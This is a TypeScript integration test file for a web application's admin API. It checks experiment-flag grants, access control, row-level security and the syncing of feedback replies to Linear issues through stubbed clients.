    expect(after.json().data.features).toEqual([{ feature: "group_bots", enabled: false }]);
  });

  it("refuses an anonymous caller", async () => {
    const res = await put(
      `/api/v1/admin/groups/${flagGroup.id}/features/group_bots`,
      null,
      { enabled: true },
    );
    expect(res.statusCode).toBe(401);
  });

  /** The set is closed in the application even though the column is free text. */
  it("refuses an unknown experiment name rather than storing it", async () => {
    const res = await put(
      `/api/v1/admin/groups/${flagGroup.id}/features/teleportation`,
      siteAdmin,
      { enabled: true },
    );
    expect(res.statusCode).toBe(422);

    const after = await get(`/api/v1/admin/groups/${flagGroup.id}/features`, siteAdmin);
    expect(after.json().data.features.map((f: { feature: string }) => f.feature)).toEqual([
      "group_bots",
    ]);
  });

  it("is 404 for a group that does not exist", async () => {
    const res = await get("/api/v1/admin/groups/does-not-exist-at-all/features", siteAdmin);
    expect(res.statusCode).toBe(404);
  });
});

/**
 * ============================================================================
 * PER-USER EXPERIMENT GRANTS (OSO-856)
 * ============================================================================
 *
 * The per-user twin of the block above. A site admin grants an experiment to a
 * named person, `GET /me` tells that person, and nobody else — not a site
 * moderator, not the person themselves — can grant it.
 */
describe("admin — per-user experiment grants", () => {
  let member: SeededUser;
  let bystander: SeededUser;

  beforeAll(async () => {
    member = await createUser({ name: "Forsøgsperson", email: `${uniq("Forsog")}@Example.test` });
    bystander = await createUser({ name: "Tilskuer" });
    cookies[member.id] = await signIn(member.id);
    cookies[bystander.id] = await signIn(bystander.id);
  });

  const put = (url: string, user: SeededUser | null, body: unknown) =>
    app.inject({
      method: "PUT",
      url,
      headers: { ...CLIENT, ...(user ? { cookie: cookies[user.id]! } : {}) },
      payload: body as object,
    });
  const experimentsOf = async (user: SeededUser): Promise<string[]> =>
    (await get("/api/v1/me", user)).json().data.experiments;

  it("finds a person by email, case-insensitively, or by id", async () => {
    const byEmail = await get(
      `/api/v1/admin/users/lookup?q=${encodeURIComponent(member.email.toUpperCase())}`,
      siteAdmin,
    );
    expect(byEmail.statusCode).toBe(200);
    expect(byEmail.json().data).toEqual({
      id: member.id,
      name: "Forsøgsperson",
      email: member.email,
      // OSO-454: the invitation facts the admin page shows beside the person.
      canInvite: true,
      invitedBy: null,
      invitedCount: 0,
      reviewAccount: false,
      dmStrangersRevoked: false,
      verification: {
        mitIdVerifiedAt: null,
        theta: null,
        request: null,
        verifiedName: null,
        nameChangesLeft: 1,
        mitidBanned: false,
        mitidReleasable: false,
        supportLog: [],
      },
      siteAdmin: false,
      suspension: null,
      // OSO-2224: whether the account has two-step, for the admin reset.
      twoStep: false,
    });

    const byId = await get(`/api/v1/admin/users/lookup?q=${member.id}`, siteAdmin);
    expect(byId.json().data.id).toBe(member.id);

    const nobody = await get("/api/v1/admin/users/lookup?q=nobody%40example.test", siteAdmin);
    expect(nobody.statusCode).toBe(404);
  });

  it("lists every experiment, off, for a person nobody has considered", async () => {
    const res = await get(`/api/v1/admin/users/${member.id}/features`, siteAdmin);
    expect(res.statusCode).toBe(200);
    expect(res.json().data.features).toEqual([
      { feature: "news", enabled: false },
      { feature: "channels", enabled: false },
      { feature: "calls", enabled: false },
      { feature: "organisations", enabled: false },
    ]);
    expect(await experimentsOf(member)).toEqual([]);
  });

  it("grants an experiment, and the person's /me reports it", async () => {
    const res = await put(`/api/v1/admin/users/${member.id}/features/news`, siteAdmin, {
      enabled: true,
    });
    expect(res.statusCode).toBe(200);
    expect(res.json().data.features).toEqual([
      { feature: "news", enabled: true },
      { feature: "channels", enabled: false },
      { feature: "calls", enabled: false },
      { feature: "organisations", enabled: false },
    ]);
    expect(await experimentsOf(member)).toEqual(["news"]);
    // Somebody else's grant is not yours.
    expect(await experimentsOf(bystander)).toEqual([]);
  });

  it("revokes it — a row of false, which /me does not report", async () => {
    const res = await put(`/api/v1/admin/users/${member.id}/features/news`, siteAdmin, {
      enabled: false,
    });
    expect(res.json().data.features).toEqual([
      { feature: "news", enabled: false },
      { feature: "channels", enabled: false },
      { feature: "calls", enabled: false },
      { feature: "organisations", enabled: false },
    ]);
    expect(await experimentsOf(member)).toEqual([]);
  });

  /** O-20: staff is not site admin. A moderator passes the guard and gets 403. */
  it("refuses a site moderator, the person themselves and an anonymous caller", async () => {
    for (const user of [siteModerator, member]) {
      expect((await get(`/api/v1/admin/users/${member.id}/features`, user)).statusCode).toBe(403);
      expect((await get(`/api/v1/admin/users/lookup?q=${member.id}`, user)).statusCode).toBe(403);
      const write = await put(`/api/v1/admin/users/${member.id}/features/news`, user, {
        enabled: true,
      });
      expect(write.statusCode).toBe(403);
    }
    const anon = await put(`/api/v1/admin/users/${member.id}/features/news`, null, {
      enabled: true,
    });
    expect(anon.statusCode).toBe(401);
    expect(await experimentsOf(member)).toEqual([]);
  });

  it("refuses an unknown experiment name rather than storing it", async () => {
    const res = await put(`/api/v1/admin/users/${member.id}/features/teleportation`, siteAdmin, {
      enabled: true,
    });
    expect(res.statusCode).toBe(422);
    const rows = await admin`SELECT feature FROM user_features WHERE user_id = ${member.id}`;
    expect(rows.map((r) => r.feature)).toEqual(["news"]);
  });

  /** Past the bigint range these used to reach Postgres and come back a 500. */
  it("answers an out-of-range id as not found or invalid, never a 500", async () => {
    for (const q of ["99999999999999999999", "9223372036854775808", "1e20"]) {
      const res = await get(`/api/v1/admin/users/lookup?q=${q}`, siteAdmin);
      expect(res.statusCode, q).toBe(404);
    }
    for (const id of ["99999999999999999999", "1e20", "9007199254740993"]) {
      const read = await get(`/api/v1/admin/users/${id}/features`, siteAdmin);
      expect(read.statusCode, id).toBe(400);
      const write = await put(`/api/v1/admin/users/${id}/features/news`, siteAdmin, { enabled: true });
      expect(write.statusCode, id).toBe(400);
    }
  });

  it("is 404 for a user that does not exist", async () => {
    expect((await get("/api/v1/admin/users/999999999/features", siteAdmin)).statusCode).toBe(404);
    const write = await put("/api/v1/admin/users/999999999/features/news", siteAdmin, {
      enabled: true,
    });
    expect(write.statusCode).toBe(404);
  });

  /** The database's half: the route is not the only thing standing in the way. */
  it("RLS: a person reads only their own rows and cannot write any", async () => {
    await admin`
      INSERT INTO user_features (user_id, feature, enabled)
      VALUES (${bystander.id}, 'news', true)
      ON CONFLICT (user_id, feature) DO UPDATE SET enabled = true`;

    const asBystander = { id: bystander.id, isStaff: false };
    const own = await withData(asBystander, (ctx) =>
      userFeaturesRepo.listFeatures(ctx, bystander.id),
    );
    expect(own).toEqual([{ feature: "news", enabled: true }]);
    const others = await withData(asBystander, (ctx) =>
      userFeaturesRepo.listFeatures(ctx, member.id),
    );
    expect(others).toEqual([]);

    await expect(
      withData(asBystander, (ctx) => userFeaturesRepo.setFeature(ctx, bystander.id, "news", false)),
    ).rejects.toThrow();

    const asStaff = await withData({ id: siteAdmin.id, isStaff: true }, (ctx) =>
      userFeaturesRepo.listFeatures(ctx, member.id),
    );
    expect(asStaff).toEqual([{ feature: "news", enabled: false }]);
  });
});

/**
 * REPLIES ⇄ LINEAR, AND "FIKSET – MANGLER SVAR" (drizzle/0132)
 *
 * Every reply is logged and becomes a comment on the row's Linear issue; a
 * reply sent before the issue existed is carried over when it is created or
 * linked; several rows may share one existing issue; and an issue completed in
 * Linear puts its rows in the "fixed, not yet told" queue with a draft.
 */
describe("feedback replies, Linear comments and the fixed queue", () => {
  let comments: { issueId: string; body: string }[];
  let issues: Map<string, { stateType: string | null }>;
  const configured = process.env.THETA_EMAILS_ENABLED;

  function stubIssues(): void {
    stubLinear({
      createIssue: async () => {
        const identifier = issueNo();
        issues.set(identifier, { stateType: "unstarted" });
        return { id: `uuid-${identifier}`, identifier, url: `https://linear.app/oso/issue/${identifier}` };
      },
      findIssue: async (identifier) => {
        const issue = issues.get(identifier);
        return issue
          ? { id: `uuid-${identifier}`, identifier, url: `https://linear.app/oso/issue/${identifier}`, stateType: issue.stateType }
          : null;
      },
      issueState: async (identifier) => {
        const issue = issues.get(identifier);
        // Rows other blocks of this file left open and linked: in progress.
        return { identifier, stateType: issue ? issue.stateType : "started" };
      },
      createComment: async (input) => {
        comments.push(input);
        return `comment-${comments.length}`;
      },
    });
  }

  beforeEach(() => {
    comments = [];
    issues = new Map();
    stubIssues();
    process.env.THETA_EMAILS_ENABLED = "1";
    resetConfig();
    installMailOutbox();
  });

  afterEach(() => {
    restoreMailOutbox();
    setLinearClient(null);
    if (configured === undefined) delete process.env.THETA_EMAILS_ENABLED;
    else process.env.THETA_EMAILS_ENABLED = configured;
    resetConfig();
  });

  const reply = (id: number, subject: string, body: string) =>
    send("POST", `/api/v1/admin/feedbacks/${id}/reply`, siteAdmin, { subject, body });
  const link = (id: number, issue: string) =>
    send("POST", `/api/v1/admin/feedbacks/${id}/linear-issue/link`, siteAdmin, { issue });
  let issueSeq = 0;
  /** A real-looking identifier, unique to this run: `OSO-<digits>`. */
  const issueNo = () => `OSO-${Date.now() % 1_000_000}${(issueSeq += 1)}`;

  it("logs every reply and posts each to the linked issue as a comment", async () => {
    const { id } = await submitFeedback({ message: "Svar-log" });
    const created = await send("POST", `/api/v1/admin/feedbacks/${id}/linear-issue`, siteAdmin);
    expect(created.statusCode).toBe(200);
    const identifier = created.json().data.linearIssueIdentifier as string;

    const first = await reply(id, "Tak", "Vi kigger på det");
    expect(first.statusCode).toBe(200);
    const second = await reply(id, "Rettet", "Nu virker det");
    const data = second.json().data;

    expect(data.replies.map((r: { subject: string }) => r.subject)).toEqual(["Tak", "Rettet"]);
    expect(data.replies.every((r: { postedToLinear: boolean }) => r.postedToLinear)).toBe(true);
    expect(data.replySubject).toBe("Rettet");
    expect(comments.map((c) => c.issueId)).toEqual([`uuid-${identifier}`, `uuid-${identifier}`]);
    expect(comments[0]!.body).toContain("**Svar sendt til Rapportør** af Siteadmin");
    expect(comments[0]!.body).toContain("**Emne:** Tak");
    expect(comments[0]!.body).toContain("Vi kigger på det");
  });

  it("carries a reply sent before the issue existed over as a comment", async () => {
    const { id } = await submitFeedback({ message: "Svar før sag" });
    await reply(id, "Tidligt svar", "Før sagen");
    expect(comments).toHaveLength(0);

    const created = await send("POST", `/api/v1/admin/feedbacks/${id}/linear-issue`, siteAdmin);
    expect(created.statusCode).toBe(200);
    expect(comments).toHaveLength(1);
    expect(comments[0]!.body).toContain("Før sagen");
    expect(created.json().data.replies[0].postedToLinear).toBe(true);
  });

  it("keeps a reply whose comment failed, and posts it with the next one", async () => {
    const { id } = await submitFeedback({ message: "Linear nede ved svar" });
    await send("POST", `/api/v1/admin/feedbacks/${id}/linear-issue`, siteAdmin);

    stubLinear({
      findIssue: async (identifier) => ({ id: `uuid-${identifier}`, identifier, url: "u", stateType: null }),
      createComment: async () => {
        throw new LinearError("nede");
      },
    });
    const failed = await reply(id, "Første", "Én");
    expect(failed.statusCode).toBe(200);
    expect(failed.json().data.replies[0].postedToLinear).toBe(false);

    stubIssues();
    await reply(id, "Anden", "To");
    expect(comments.map((c) => c.body.includes("Én") || c.body.includes("To"))).toEqual([true, true]);
    expect(comments[0]!.body).toContain("Én");
  });

  it("links several feedbacks to one existing issue, by identifier or URL", async () => {
    const identifier = issueNo();
    issues.set(identifier, { stateType: "started" });
    const a = await submitFeedback({ message: "Første rapport" });
    const b = await submitFeedback({ message: "Anden rapport" });
    await reply(b.id, "Tak", "Kendt fejl");

    const first = await link(a.id, identifier.toLowerCase());
    expect(first.statusCode).toBe(200);
    expect(first.json().data.linearIssueIdentifier).toBe(identifier);
    expect(first.json().data.can.linkLinearIssue).toBe(false);

    const second = await link(b.id, `https://linear.app/oso/issue/${identifier}/en-titel`);
    expect(second.statusCode).toBe(200);
    expect(second.json().data.linearIssueIdentifier).toBe(identifier);
    // b's earlier reply went to the shared issue.
    expect(comments).toHaveLength(1);
    expect(comments[0]!.body).toContain("Kendt fejl");

    // The same link again is the same answer; another issue is a 409.
    expect((await link(a.id, identifier)).statusCode).toBe(200);
    const other = issueNo();
    issues.set(other, { stateType: "started" });
    const conflict = await link(a.id, other);
    expect(conflict.statusCode).toBe(409);
    expect(conflict.json().error.code).toBe("conflict");
  });

  it("refuses an issue Linear does not have, and a reference that is not one", async () => {
    const { id } = await submitFeedback({ message: "Ukendt sag" });
    const missing = await link(id, "OSO-999999");
    expect(missing.statusCode).toBe(422);
    expect(missing.json().error.code).toBe("validationFailed");
    expect(missing.json().error.fields).toEqual([
      expect.objectContaining({ path: "issue", code: "notFound" }),
    ]);
    expect((await link(id, "noget vrøvl")).statusCode).toBe(422);
  });

  it("puts a row whose issue completed in the fixed queue, with a draft, until it is answered", async () => {
    const message = uniq("Fikset-kø");
    const { id } = await submitFeedback({ message });
    const created = await send("POST", `/api/v1/admin/feedbacks/${id}/linear-issue`, siteAdmin);
    const identifier = created.json().data.linearIssueIdentifier as string;
    issues.set(identifier, { stateType: "completed" });

    const synced = await send("POST", "/api/v1/admin/feedbacks/sync-linear?limit=100", siteAdmin);
    expect(synced.statusCode).toBe(200);

    const queue = await get(
      `/api/v1/admin/feedbacks?awaitingFixReply=true&q=${encodeURIComponent(message)}`,
      siteAdmin,
    );
    const [row] = queue.json().data;
    expect(row.id).toBe(id);
    expect(row.status).toBe("solved");
    expect(row.fixedAt).not.toBeNull();
    expect(row.awaitingFixReply).toBe(true);
    expect(row.fixReplyDraft.subject).toBe("Vi har rettet det, du skrev om");

    const counts = await get(
      `/api/v1/admin/feedbacks/counts?q=${encodeURIComponent(message)}`,
      siteAdmin,
    );
    expect(counts.json().data.awaitingFixReply).toBe(1);

    // Answering it takes it out of the queue.
    await reply(id, row.fixReplyDraft.subject, row.fixReplyDraft.body);
    const after = await get(
      `/api/v1/admin/feedbacks?awaitingFixReply=true&q=${encodeURIComponent(message)}`,
      siteAdmin,
    );
    expect(after.json().data).toEqual([]);
  });

  it("'Intet svar nødvendigt' takes a fixed row out of the queue, and can be undone", async () => {
    const message = uniq("Intet svar");
    const identifier = issueNo();
    issues.set(identifier, { stateType: "completed" });
    const { id } = await submitFeedback({ message });

    // Linking to an issue that is already done marks the row fixed at once.
    const linked = await link(id, identifier);
    expect(linked.json().data.awaitingFixReply).toBe(true);

    const dismissed = await send("PATCH", `/api/v1/admin/feedbacks/${id}`, siteAdmin, {
      fixReplyDismissed: true,
    });
    expect(dismissed.statusCode).toBe(200);
    expect(dismissed.json().data.awaitingFixReply).toBe(false);
    expect(dismissed.json().data.fixReplyDraft).toBeNull();

    const undone = await send("PATCH", `/api/v1/admin/feedbacks/${id}`, siteAdmin, {
      fixReplyDismissed: false,
    });
    expect(undone.json().data.awaitingFixReply).toBe(true);
  });

  it("the hourly job applies a completed issue to every row that shares it", async () => {
    const identifier = issueNo();
    issues.set(identifier, { stateType: "started" });
    const a = await submitFeedback({ message: "Job A" });
    const b = await submitFeedback({ message: "Job B" });
    await link(a.id, identifier);
    await link(b.id, identifier);

    issues.set(identifier, { stateType: "completed" });
    const result = await runFeedbackLinearSyncJob();
    expect(result.moved).toBeGreaterThanOrEqual(2);

    const rows = await admin<{ status: string; fixed_at: Date | null }[]>`
      SELECT status, fixed_at FROM feedbacks WHERE id IN (${a.id}, ${b.id})`;
    expect(rows.map((r) => r.status)).toEqual(["solved", "solved"]);
    expect(rows.every((r) => r.fixed_at != null)).toBe(true);
  });
});
